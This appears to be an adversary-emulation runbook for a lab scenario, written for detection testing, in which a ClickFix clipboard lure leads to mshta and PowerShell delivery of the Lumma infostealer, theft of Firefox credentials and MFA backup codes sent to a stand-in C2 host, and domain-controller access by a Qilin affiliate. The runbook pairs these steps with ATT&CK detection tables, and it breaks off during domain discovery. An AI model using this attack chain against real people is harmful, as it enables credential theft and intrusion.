# ClickFix/Qilin Scenario

[1]:https://www.ahnlab.com/en/contents/content-center/35984

[2]:https://www.bitdefender.com/en-us/blog/labs/lummastealer-second-life-castleloader

[3]:https://sed-cms.broadcom.com/sites/default/files/2026-01/RWN-2026-WP100_1.pdf

[4]:https://research.checkpoint.com/2019/decypherit-all-eggs-in-one-basket/

[5]:https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/

[6]:https://www.crowdstrike.com/en-us/blog/lumma-stealer-with-cypherit-phishing-lure/

[7]:https://cyberpress.org/qilin-ransomware-exploits-tpwsav-sys-driver

[8]:https://www.forcepoint.com/blog/x-labs/unmasking-lumma-stealer-campaign

[9]:https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube

[10]:https://www.genians.co.kr/en/blog/threat_intelligence/lumma-infostealer

[11]:https://www.halcyon.ai/blog/new-qilin-b-ransomware-variant-boasts-enhanced-encryption-and-defense-evasion

[12]:https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/

[13]:https://www.netskope.com/blog/beyond-signatures-detecting-lumma-stealer-with-an-ml-powered-sandbox#

[14]:https://outpost24.com/blog/lummac2-anti-sandbox-technique-trigonometry-human-detection/

[16]:https://www.picussecurity.com/resource/blog/lumma-infostealer-continues-its-github-social-engineering-campaign

[15]:https://www.picussecurity.com/resource/blog/qilin-ransomware

[17]:https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha

[18]:https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf

[19]:https://www.sophos.com/en-us/blog/qilin-ransomware-caught-stealing-credentials-stored-in-google-chrome

[20]:https://www.sophos.com/en-us/blog/i-am-not-a-robot-clickfix-used-to-deploy-stealc-and-qilin

[21]:https://www.threatlocker.com/blog/qilin-raas-group-technical-analysis-from-initial-access-to-beaconing

[22]:https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/

[23]:https://www.trendmicro.com/en_us/research/25/j/agenda-ransomware-deploys-linux-variant-on-windows-systems.html

[25]:https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel/blob/main/2025-05-19-IOCs-for-CypherIT-and-AutoIt-used-in-distribution-of-Lumma-Stealer.txt

[24]:https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/

[26]:https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/

[27]:https://zensec.co.uk/blog/unmasking-qilin-the-ransomware-tactics-you-cant-afford-to-ignore/

[28]:https://www.zscaler.com/blogs/security-research/frenchy-shellcode-wild

## Step 0 - Setup

### Voice Track

The following procedures set up the ClickFix/Qilin scenario.

### Procedures

- From your localhost, initiate an RDP session to the Kali attack host `trex
(75.2.0.70)` if not already established

  | Destination | Username | Password
  |  - | - | -
  | 75.2.0.70 | op1 | Atrocious-Cathedral

- ☣️ In a new bash terminal window, start the C2 server with the detections c2
config.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer
  sudo chmod +x controlServer
  sudo ./controlServer -c config/clickfix_qilin_det.yml
  ```

  - ***Expected Output***

    ```text
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler lumma
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler simplefileserver
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler clickfix
    ...
       [INFO] 2026/06/15 14:30:41 Waiting for connections
    ```

- ☣️ In a new terminal window, run the following command to generate an SSL
certificate and use it to start the rclone webdav server

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd
  openssl req -x509 -newkey rsa:4096 -sha256 -days 365 -nodes \
    -keyout rclone_key.pem -out rclone_cert.pem \
    -subj "/C=CR/ST=FiveDeaths/L=IslaMuerta/O=InGen/OU=Factory/CN=muldoonclevergirl.net"
  sudo rclone serve webdav /srv/http --addr 75.2.0.70:8004 --cert rclone_cert.pem --key rclone_key.pem
  ```

  - ***Expected Output***

    ```text
    2026/07/01 17:28:21 NOTICE: Config file "/root/.config/rclone/rclone.conf" not found - using defaults
    2026/07/01 17:28:21 NOTICE: Local file system at /srv/http: WebDav Server started on [https://75.2.0.70:8004/]
    ```

- ☣️ From your localhost, initiate an RDP session to the Jumpbox host `jumpbox
(11.11.110.37)` if one does not already exist.

  | Destination | Username | Password
  |  - | - | -
  | 11.11.110.37 | op1 | Atrocious-Cathedral

## Step 1 - Initial Access

### Voice Track

The victim user browses to a legitimate, but compromised, website. The site
contains malicious Javascript that performs browser fingerprinting and displays
a fake ClickFix human verification workflow screen. The Javascript also
populates the victim's clipboard with a malicious command. The victim follows
the on-screen prompts, which causes them to paste and execute the malicious
`mshta.exe` command into the Windows run dialogue box via `Win+R`.

The
`mshta.exe` command downloads a legitimate file with malicious HTA content
appended to it, which `mshta` then executes. The malicious HTA content executes
additional Javascript that in turn executes malicious PowerShell that decrypts
and executes a further embedded PowerShell script. This final script downloads
and extracts malicious zip archive `X12.zip` containing a Lumma infostealer
installer `PartyStopped.exe`.

The script then executes the installer, which
drops several files, including a batch script `truck.pst` that it then executes.
This batch script will check for certain security software processes and then
delay further execution by repeatedly pinging `localhost`.

### Procedures

- Switch to the Guacamole session to the initial victim workstation in your
jumpbox browser. Open a new Firefox tab and browse to
`http://welc0metojurassicp4rk.org/` (you can use the Guacamole sidebar menu to
copy-paste). Confirm that the fake human verification prompt appears after a few
seconds. Check the `Verify you are human` box to advance to the next stage in
the verification flow. Do not copy/paste anything at this time.

- 📸 Screenshot the following items:
  - 📺 The RDP window

- Once the verification instructions appear, right-click the Windows start menu
icon *in the Guacamole session*, press `Run`, and then press Ctrl+V to paste in
the clipboard contents. Do NOT press Win+R like the instructions say because
that will open up the run dialog box in the jumpbox and not in the Guacamole
browser session. Make sure not to copy anything else during this procedure. Once
the contents are pasted in the Windows run dialog box, press Enter to execute
the command. If a pop-up appears regarding invalid certificates, press `Yes` in
the dialogue box. This will trigger the mshta->Javascript->PowerShell chain to
download and execute the Lumma installer.

- 🕑 Record the timestamp

- ☣️ Switch to Kali and confirm `simplefileserver` output indicating that the
mshta file `sh2cu28aj` and malicious zip `X12.zip` were downloaded

- 📸 Screenshot the following items:
  - 📕 Adversary output

- 🕑 Record the timestamp

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Execution | T1204.004 | User Execution: Malicious Copy and Paste | Windows | `esattler` clipboard-hijacked commands spawns mshta.exe, logged with User field `esattler` | High | JavaScript from compromised site puts a malicious mshta.exe command into the user's clipboard using the `document.execCommand('copy')` JavaScript function, which the user then pastes into the Win+R prompt and executes. | dimetrodon (10.22.4.101) | esattler | [copyToClipboard](../Resources/controlServer/handlers/clickfix/static/instructions.js#L64-L87) | [12], [17], [20], [24]
| Defense Evasion | T1218.005 | System Binary Proxy Execution: Mshta | Windows | `mshta.exe` (spawned by explorer.exe) downloads and executes HTA content from  `https://ingensolutionscorp.com/files/sh2cu28aj`. | High | Victim user executes `mshta.exe` to download and execute malicious content from `https://ingensolutionscorp.com/files/sh2cu28aj` | dimetrodon (10.22.4.101) | esattler | [instructions.js](../Resources/controlServer/handlers/clickfix/static/instructions.js#L98-L99) | [12], [17], [24]
| Command and Control | T1105 | Ingress Tool Transfer | Windows | `mshta.exe` downloads content from `https://ingensolutionscorp.com/files/sh2cu28aj` | High | `mshta.exe` downloads a file from `https://ingensolutionscorp.com/files/sh2cu28aj` containing malicious HTA content | dimetrodon (10.22.4.101) | esattler | [template.hta](../Resources/ClickFix/template.hta) | [17], [24]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | File downloaded from `https://ingensolutionscorp.com/files/sh2cu28aj` is the legitimate tool `mrinfo.exe` with malicious HTA content appended to it. | High | Victim user downloads legitimate PE file `mrinfo.exe` that contains malicious HTA content appended to it | dimetrodon (10.22.4.101) | esattler | [packager.ps1](../Resources/ClickFix/packager.ps1#L258-L264) | [17]
| Execution | T1059.007 | Command and Scripting Interpreter: JavaScript | Windows | `mshta.exe` embedded JScript content from the HTA | High | `mshta.exe` executes obfuscated JavaScript from the downloaded HTA content. | dimetrodon (10.22.4.101) | esattler | [template.hta](../Resources/ClickFix/template.hta#L19-L20) | [17], [24]
| Defense Evasion | T1027.010 | Obfuscated Files or Information: Command Obfuscation | Windows | the HTA-embedded JavaScript uses `String.fromCharCode` and variable substitution to construct its command string | High | JavaScript executed by `mshta.exe` obfuscates its commands using `String.fromCharCode` and variable substitution. | dimetrodon (10.22.4.101) | esattler | [template.hta](../Resources/ClickFix/template.hta#L19-L20) | [17]
| Execution | T1059.001 | Command and Scripting Interpreter: PowerShell | Windows | `mshta.exe` spawns `powershell.exe` with the AES decryption routine in its command line | High | JavaScript executed by `mshta.exe` runs PowerShell to execute additional commands | dimetrodon (10.22.4.101) | esattler | [template.hta](../Resources/ClickFix/template.hta#L19-L20) | [17], [24]
| Defense Evasion | T1027.013 | Obfuscated Files or Information: Encrypted/Encoded File | Windows | Powershell.exe's command line contains an AES decryption routine (hex-decode -> AES CreateDecryptor -> TransformFinalBlock) operating on an embedded ciphertext block | High | Powershell command executed by `mshta.exe` contains an AES-encrypted PowerShell script. | dimetrodon (10.22.4.101) | esattler | [encrypted_runner_template.ps1](../Resources/ClickFix/encrypted_runner_template.ps1) | [17]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | Powershell.exe's command line contains the embedded encoded payload in a randomly-named variable | High | Powershell command executed by `mshta.exe` contains an embedded AES-encrypted PowerShell script. | dimetrodon (10.22.4.101) | esattler | [encrypted_runner_template.ps1](../Resources/ClickFix/encrypted_runner_template.ps1) | [17]
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | Powershell.exe decrypts and invokes the result via a SubString split at the end of the same command line | High | Powershell command executed by `mshta.exe` AES-decrypts the embedded PowerShell script and executes it. | dimetrodon (10.22.4.101) | esattler | [encrypted_runner_template.ps1](../Resources/ClickFix/encrypted_runner_template.ps1#L28-L37) | [17]
| Command and Control | T1105 | Ingress Tool Transfer | Windows | `powershell.exe` downloads and extracts `X12.zip` from `https://ingensolutionscorp.com/files/X12.zip`. | High | `powershell.exe` downloads and extracts `X12.zip` to %temp%, then executes the first achive entry | dimetrodon (10.22.4.101) | esattler | [Download-Payload](../Resources/ClickFix/runner.ps1#L46-L52), [Extract-Exec](../Resources/ClickFix/runner.ps1#L24-L33) | [17], [24]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | `PartyStopped.exe` contains and drops numerous `*.pst` files | High | `PartyStopped.exe` is an NSIS installer that contains and drops numerous `*.pst` files | dimetrodon (10.22.4.101) | esattler | [installer.nsi](../Resources/lumma/tools/installer/nsis/installer.nsi#L22-L24) | [13], [17]
| Execution | T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Windows | `PartyStopped.exe` spawns cmd.exe with input redirection from `truck.pst` | High | `PartyStopped.exe` executes batch script `truck.pst` | dimetrodon (10.22.4.101) | esattler | [installer.nsi](../Resources/lumma/tools/installer/nsis/installer.nsi#L32) | [13], [17]
| Discovery | T1518.001 | Software Discovery: Security Software Discovery | Windows | `cmd.exe` spawns `tasklist` piped to `findstr` twice, checking for `wrsa/opssvc` and then `AvastUI/SophosHealth/ekrn/bdservicehost/nsWscSvc/AVGUI` | Low | Batch script `truck.pst` executes `tasklist` and `findstr` to look for security processes on the current host. | dimetrodon (10.22.4.101) | esattler | [loader.bat.in](../Resources/lumma/tools/installer/nsis/loader.bat.in#L47-L53) | [2], [8], [10], [17], [24]
| Defense Evasion | T1678 | Delay Execution | Windows | `cmd.exe` executes `ping -n 203 127.0.0.1` | High | Batch script `truck.pst` pings localhost 203 times to delay further execution | dimetrodon (10.22.4.101) | esattler | [loader.bat.in](../Resources/lumma/tools/installer/nsis/loader.bat.in#L47-L50) | [8], [17]

## Step 2 - Credential Access, Collection, and Exfiltration

### Voice Track

Once the Lumma installer batch script finishes delaying initial execution,
it reconstructs a legitimate AutoIt script executor (`images.com`) and a
malicious AutoIt compiled script (`L`). It then executes the AutoIt script,
which performs process hollowing on a 32-bit `certutil.exe` process to execute
an embedded Lumma infostealer payload.

On execution, Lumma will first
perform anti-sandbox checks by waiting for human-like mouse movements. The
infostealer will then download a configuration file from the C2 server that
indicates what information to steal. The infostealer will proceed to enumerate
directories for files of interest and to steal sensitive Firefox files for
browser credentials, cookies, and history. Collected files are compressed into
zip archives and exfiltrated via HTTPS POST requests to the C2 server. One of
the exfiltrated files of interest is the `backuptokens.txt` file containing
static MFA tokens for the victim user. This file, along with the exfiltrated
Firefox credentials, allows the adversary to later sell access to this user as
part of an Initial Access Broker service.

### Procedures

- On the victim workstation, wait about 3-4 minutes for the initial script delay
to complete. After the delay, move the mouse in slow, smooth movements, and
periodically switch to the Kali C2 server to check for a Lumma infostealer
connection. If no connection appears, move the mouse on the victim workstation
again for several seconds and check again in order for the infostealer to move
past its anti-sandbox checks.

- ☣️ Switch to Kali and confirm Lumma handler output indicating that the
configuration was downloaded and that the exfiltrated zip files were received.

- 📸 Screenshot the following items:
  - 📕 Adversary output

- 🕑 Record the timestamp

- ☣️ On Kali, run the following commands to unzip the exfiltrated Firefox zip and
confirm that the FireFox credential files were exfiltrated.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer/files
  sudo unzip MozillaFirefox.zip -d moz
  ls -al moz
  ```

  - ***Expected Output***

    ```text
    Archive:  MozillaFirefox.zip
      inflating: moz/cert9.db            
      inflating: moz/cookies.sqlite      
      inflating: moz/formhistory.sqlite  
      inflating: moz/key4.db             
      inflating: moz/logins.json         
      inflating: moz/places.sqlite       
    total 6412
    drwxr-xr-x 2 root root    4096 Jul  1 18:02 .
    drwxr-xr-x 3 root root    4096 Jul  1 18:02 ..
    -rw-r--r-- 1 root root  229376 Jul  1 18:01 cert9.db
    -rw-r--r-- 1 root root  524288 Jul  1 18:01 cookies.sqlite
    -rw-r--r-- 1 root root  262144 Jul  1 18:01 formhistory.sqlite
    -rw-r--r-- 1 root root  294912 Jul  1 18:01 key4.db
    -rw-r--r-- 1 root root    1431 Jul  1 18:01 logins.json
    -rw-r--r-- 1 root root 5242880 Jul  1 18:01 places.sqlite
    ```

- 📸 Screenshot the following items:
  - 📕 Adversary output

- ☣️ On Kali, run the following commands to unzip the exfiltrated user files and
view the exfiltrated backup MFA codes. Keep the output open and available to use
the codes in the next step.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer/files
  sudo unzip ImportantFiles_Desktop.zip -d desktop
  cat desktop/backuptokens.txt
  ```

  - ***Expected Output***

    ```text
    Archive:  ImportantFiles_Desktop.zip
     inflating: desktop/backuptokens.txt
    #backup codes
    ```

- 📸 Screenshot the following items:
  - 📕 Adversary output

- Switch to your RDP session to the jumpbox and go to your Guacamole session to
the workstation. Right click on the Windows menu icon, select `Shut down or sign
out`, then select `Disconnect` to leave the session without completely signing
out. This simulates a user stepping away from their desk for a break or meeting,
which is common behavior during the workday.

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | `cmd.exe` executes `extrac32 /Y /E plane.pst *.*` | High | Batch script `truck.pst` decompresses cab file `plane.pst` containing chunks of additional tooling. | dimetrodon (10.22.4.101) | esattler | [loader.bat.in](../Resources/lumma/tools/installer/nsis/loader.bat.in#L58-L65) | [2], [8], [10], [24]
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | `cmd.exe` spawns `findstr` as part of reconstructing `38190769\images.com` and `38190769\L` (chunk-filtering) | High | Batch script `truck.pst` combines file chunks to rebuild the AutoIt executor and malicious AutoIt script | dimetrodon (10.22.4.101) | esattler | [loader.bat.in](../Resources/lumma/tools/installer/nsis/loader.bat.in#L66-L70) | [8], [10], [17], [24]
| Defense Evasion | T1036.003 | Masquerading: Rename Legitimate Utilities | Windows | Reconstructed file `images.com` is a renamed legitimate third-party AutoIt executor binary. | High | Reconstructed file `images.com` is a renamed legitimate third-party AutoIt executor binary. | dimetrodon (10.22.4.101) | esattler | [packager.ps1](../Resources/lumma/tools/installer/nsis/packager.ps1#L78-L106) | [2], [8], [10], [17], [24]
| Execution | T1059.010 | Command and Scripting Interpreter: AutoHotKey & AutoIT | Windows | `cmd.exe` executes `start images.com L`  | High | Batch script `truck.pst` runs malicious AutoIt script | dimetrodon (10.22.4.101) | esattler | [loader.bat.in](../Resources/lumma/tools/installer/nsis/loader.bat.in#L72-L75) | [17], [24]
| Defense Evasion | T1620 | Reflective Code Loading | Windows | `images.com` executes code in-process with no separate file or disk artifact  | High | Malicious AutoIt script executes shellcode | dimetrodon (10.22.4.101) | esattler | [loader.au3.in](../Resources/lumma/tools/installer/autoit/loader.au3.in#L42-L53) | [4], [6], [8], [10], [25]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | Compiled AutoIt script `L` contains embedded shellcode | High | Malicious AutoIt script contains embedded shellcode | dimetrodon (10.22.4.101) | esattler | [loader.au3.in](../Resources/lumma/tools/installer/autoit/loader.au3.in#L43-L44), [CMakeLists.txt](../Resources/lumma/tools/installer/CMakeLists.txt#L22), [Loader Packager](../Resources/lumma/shellcode/tools/packager.cpp) | [4], [6], [8], [10], [25]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | Compiled script `L` on disk contains an embedded RC4-encrypted payload  | High | Malicious AutoIt script contains embedded RC4-encrypted payload | dimetrodon (10.22.4.101) | esattler | [loader.au3.in](../Resources/lumma/tools/installer/autoit/loader.au3.in#L43-L44), [CMakeLists.txt](../Resources/lumma/tools/installer/CMakeLists.txt#L22), [Loader Packager](../Resources/lumma/shellcode/tools/packager.cpp#L124-L132) | [4], [6], [25]
| Defense Evasion | T1027.007 | Obfuscated Files or Information: Dynamic API Resolution | Windows | `images.com` resolves API function addresses at runtime via `GetProcAddress` | High | Shellcode dynamically resolves API functions using `GetProcAddress` | dimetrodon (10.22.4.101) | esattler | [FetchFunctions](../Resources/lumma/shellcode/src/loader/entry.cpp#L215-L302) | [4], [28]
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | `images.com` decrypts its payload in-process | High | Shellcode RC4-decrypts payload | dimetrodon (10.22.4.101) | esattler | [DecryptAndDecompressPayload](../Resources/lumma/shellcode/src/loader/entry.cpp#L645-L727) | [4], [6], [25]
| Defense Evasion | T1027.015 | Obfuscated Files or Information: Compression | Windows | `images.com` decompresses its payload in-process | High | Shellcode LZNT1-decompresses the decrypted payload | dimetrodon (10.22.4.101) | esattler | [DecryptAndDecompressPayload](../Resources/lumma/shellcode/src/loader/entry.cpp#L645-L727) | [2], [25]
| Defense Evasion | T1055.012 | Process Injection: Process Hollowing | Windows | `images.com` performs process hollowing to run a 32-bit PE in a 32-bit `C:\Windows\Syswow64\certutil.exe` target process | High | Shellcode executes Lumma in `C:\Windows\Syswow64\certutil.exe` via process-hollowing | dimetrodon (10.22.4.101) | esattler | [PerformProcessHollowing](../Resources/lumma/shellcode/src/loader/entry.cpp#L398-L643) | [4], [10], [25], [28]
| Defense Evasion | T1027.007 | Obfuscated Files or Information: Dynamic API Resolution | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process dynamically resolves API functions. | High | Lumma dynamically resolves API functions | dimetrodon (10.22.4.101) | esattler | [functions.cpp](../Resources/lumma/stealer/src/functions.cpp) | [18], [22]
| Defense Evasion | T1106 | Native API | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process uses Heaven's gate to execute API calls in 64-bit mode from a 32-bit process | High | Lumma uses Heaven's gate to execute API calls in 64-bit mode from a 32-bit process | dimetrodon (10.22.4.101) | esattler | [gatekeeper](../Resources/lumma/shellcode/src/gatekeeper), [FetchFunctions](../Resources/lumma/stealer/src/functions.cpp#L122-L193), [ZwWriteFile example invocation](../Resources/lumma/stealer/src/util.cpp#L18-L28) | [12], [18], [22]
| Defense Evasion | T1622 | Debugger Evasion | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process uses Heaven's gate to execute API calls in 64-bit mode from a 32-bit process | High | Lumma uses Heaven's gate to execute API calls in 64-bit mode from a 32-bit process | dimetrodon (10.22.4.101) | esattler | [gatekeeper](../Resources/lumma/shellcode/src/gatekeeper), [FetchFunctions](../Resources/lumma/stealer/src/functions.cpp#L122-L193), [ZwWriteFile example invocation](../Resources/lumma/stealer/src/util.cpp#L18-L28) | [12], [18], [22]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` resolves `https://dennishastheembryos.com/api` and sends an HTTPS POST request to `27.45.99.108:443`. | High | Lumma downloads configuration file over HTTPS from `https://dennishastheembryos.com/api`. | dimetrodon (10.22.4.101) | esattler | [PerformHttpPost](../Resources/lumma/stealer/src/comms.cpp#L20-L167) | [9], [12], [18], [22]
| Command and Control | T1573.002 | Encrypted Channel: Asymmetric Cryptography | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` communicates with `dennishastheembryos.com` (`27.45.99.108:443`) over HTTPS | High | Lumma communicates with `https://dennishastheembryos.com/api` over HTTPS. | dimetrodon (10.22.4.101) | esattler | [PerformHttpPost](../Resources/lumma/stealer/src/comms.cpp#L46) | [9], [12]
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process base64-decodes downloaded configuration. | High | Lumma base64-decodes configuration | dimetrodon (10.22.4.101) | esattler | [FetchConfig](../Resources/lumma/stealer/src/config.cpp#L497-L505), [PI_Base64DecodeInPlace](../Resources/lumma/stealer/src/pi_base64.cpp#L82-L163) | [14], [26]
| Defense Evasion | T1140 | Deobfuscate/Decode Files or Information | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process XOR-decrypts downloaded configuration. | High | Lumma XOR-decrypts configuration | dimetrodon (10.22.4.101) | esattler | [FetchConfig](../Resources/lumma/stealer/src/config.cpp#L507-L513), [XorInPlace](../Resources/lumma/stealer/src/xor.cpp#L7-L26) | [14], [26]
| Discovery | T1083 | File and Directory Discovery | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process iterates over various directories to search for files of interest | Low | Lumma iterates over various directories to search for files of interest | dimetrodon (10.22.4.101) | esattler | [SearchAndCollect](../Resources/lumma/stealer/src/stealer.cpp#L40-L300), [PerformCollection](../Resources/lumma/stealer/src/stealer.cpp#L929-L1013) | [12], [22]
| Collection | T1119 | Automated Collection | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` copies `C:\Users\esattler\Desktop\backuptokens.txt` to `Important_Files\Desktop` | Medium | Lumma iterates over various directories to collect files of interest | dimetrodon (10.22.4.101) | esattler | [SearchAndCollect](../Resources/lumma/stealer/src/stealer.cpp#L40-L300), [PerformCollection](../Resources/lumma/stealer/src/stealer.cpp#L929-L1013) | [12], [22], [26]
| Collection | T1005 | Data from Local System | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` copies `C:\Users\esattler\Desktop\backuptokens.txt` to `Important_Files\Desktop` | Medium | Lumma iterates over various directories to collect files of interest | dimetrodon (10.22.4.101) | esattler | [SearchAndCollect](../Resources/lumma/stealer/src/stealer.cpp#L40-L300), [PerformCollection](../Resources/lumma/stealer/src/stealer.cpp#L929-L1013) | [12], [22], [26]
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` accesses `backuptokens.txt` from the user's desktop | Critical | Lumma accesses files in user's desktop that potentially contain sensitive information | dimetrodon (10.22.4.101) | esattler | [SearchAndCollect](../Resources/lumma/stealer/src/stealer.cpp#L40-L300), [Infostealer Config](../Resources/controlServer/handlers/lumma/configs/dennisthemenace.json#L192-L209) | [12], [22], [26]
| Credential Access | T1555.003 | Credentials from Password Stores: Credentials from Web Browsers | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process collects `key4.db` and `logins.json` files from the user's FireFox directory | Critical | Lumma collects FireFox credential files `key4.db` and `logins.json` | dimetrodon (10.22.4.101) | esattler | [StealFromFirefoxBasedBrowser](../Resources/lumma/stealer/src/stealer.cpp#L538-L596) | [12], [18], [22], [26]
| Credential Access | T1539 | Steal Web Session Cookie | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process collects `cookies.sqlite` cookies database file from the user's FireFox directory | Critical | Lumma collects `cookies.sqlite` Firefox cookies database file | dimetrodon (10.22.4.101) | esattler | [StealFromFirefoxBasedBrowser](../Resources/lumma/stealer/src/stealer.cpp#L538-L596) | [12], [18], [22], [26]
| Discovery | T1217 | Browser Information Discovery | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process collects browser information files `cert9.db`, `formhistory.sqlite`, and `places.sqlite` from the user's FireFox directory | Low | Lumma collects browser information files `cert9.db`, `formhistory.sqlite`, and `places.sqlite` from the user's FireFox directory | dimetrodon (10.22.4.101) | esattler | [StealFromFirefoxBasedBrowser](../Resources/lumma/stealer/src/stealer.cpp#L538-L596) | [12], [18], [22], [26]
| Collection | T1074.001 | Data Staged: Local Data Staging | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process creates staging directories such as `ImportantFiles\Desktop` and `MozillaFirefox` and populates them with collected files | Medium | Lumma creates staging directories such as `ImportantFiles\Desktop` and `MozillaFirefox` and populates them with collected files | dimetrodon (10.22.4.101) | esattler | [CollectFiles](../Resources/lumma/stealer/src/stealer.cpp#L520-L530) | [12], [18], [22]
| Collection | T1560.002 | Archive Collected Data: Archive via Library | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process compresses staging directories into .zip files such as `MozillaFirefox.zip` and `ImportantFiles_Desktop.zip` | Medium | Lumma compresses staging directories into .zip files such as `MozillaFirefox.zip` and `ImportantFiles_Desktop.zip` | dimetrodon (10.22.4.101) | esattler | [CompressToArchive](../Resources/lumma/stealer/src/stealer.cpp#L302-L488), [zip](../Resources/lumma/stealer/src/zip) | [9], [18], [26]
| Exfiltration | T1041 | Exfiltration Over C2 Channel | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` sends the archive files over the existing HTTPS session to `https://dennishastheembryos.com/api` via HTTPS POST requests | Critical | Lumma exfiltrates .zip files such as `MozillaFirefox.zip` and `ImportantFiles_Desktop.zip` to `https://dennishastheembryos.com/api` via HTTPS POST requests | dimetrodon (10.22.4.101) | esattler | [ExfilStagingDir](../Resources/lumma/stealer/src/stealer.cpp#L1015-L1151) | [9], [18], [22], [26]
| Exfiltration | T1020 | Automated Exfiltration | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process programatically exfiltrates .zip files to `https://dennishastheembryos.com/api` | Critical | Lumma programatically exfiltrates .zip files to `https://dennishastheembryos.com/api` | dimetrodon (10.22.4.101) | esattler | [ExfilStagingDir](../Resources/lumma/stealer/src/stealer.cpp#L1015-L1151) | [9], [18], [22], [26]
| Exfiltration | T1030 | Data Transfer Size Limits | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process chunks exfiltrated .zip files to transfer only 20MB max at a time. | Critical | Lumma chunks exfiltrated .zip files to transfer only 20MB max at a time. | dimetrodon (10.22.4.101) | esattler | [ExfilStagingDir](../Resources/lumma/stealer/src/stealer.cpp#L1060-L1083) | [12], [22]
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion | Windows | Hollowed `C:\Windows\Syswow64\certutil.exe` process deletes created .zip files and staging directories, such as `ImportantFiles\Desktop` and `ImportantFiles_Desktop.zip` | High | Lumma deletes created .zip files and staging directories. | dimetrodon (10.22.4.101) | esattler | [RemoveStagingDirectories](../Resources/lumma/stealer/src/cleanup.cpp#L250-L276) | [16]

## Step 3 - Initial Access and Discovery (RAS)

### Voice Track

The first adversary sells the exfiltrated credentials and MFA tokens, which are
purchased by a second adversary (Qilin ransomware affiliate). All of this
happens in the background unknown to the user.

The Qilin ransomware
affiliate uses the domain admin credentials and backup MFA token to authenticate
to the victim environment's SSO and connect to the Domain Controller
`triceratops` over Guacamole.

Once on the Domain Controller, the ransomware
affiliate executes various PowerShell commands to perform Active
Directory-related discovery.

### Procedures

- ☣️ From your Kali machine, close any currently open Firefox windows. Open a new
bash terminal prompt and run the following command to open a browser via proxy.

  ```bash
  proxychains4 -f /etc/proxy-det-scen-1.conf firefox
  ```

- ☣️ In Firefox, browse to `https://sso.islanublar.net/` and log in using the
below domain admin credentials.

  | Destination | Username | Password
  |  - | - | -
  | https://sso.islanublar.net/ | esattler | Pixel-Sunset

- ☣️ When prompted for an MFA token, select `Select another authentication
method`, then select `Recovery keys`. Copy the first MFA token from the
exfiltrated backup tokens from the end of step 2. Paste the code and press enter
to log in.

- ☣️ Open the Guacamole application in a new tab and select the domain controller
host `triceratops` to connect to it. Log in using the following credentials. Set
`islanublar.net` as the domain.

  | Destination | Username | Password
  |  - | - | -
  | triceratops | esattler | Pixel-Sunset

- ☣️ In the victim domain controller, open an admin PowerShell prompt and run the
following command to enumerate domain computers (use the Guacamole sidebar menu
to copy-paste).

  ```psh
  Get-ADComputer -Filter * | Select-Object Name
  ```

  - ***Expected Output***

    ```text
    Name
    ----
    TRICERATOPS
    BRACHIO
    GIANTSLOTH
    ARCTODUS
    MAMMOTH
    STEGO
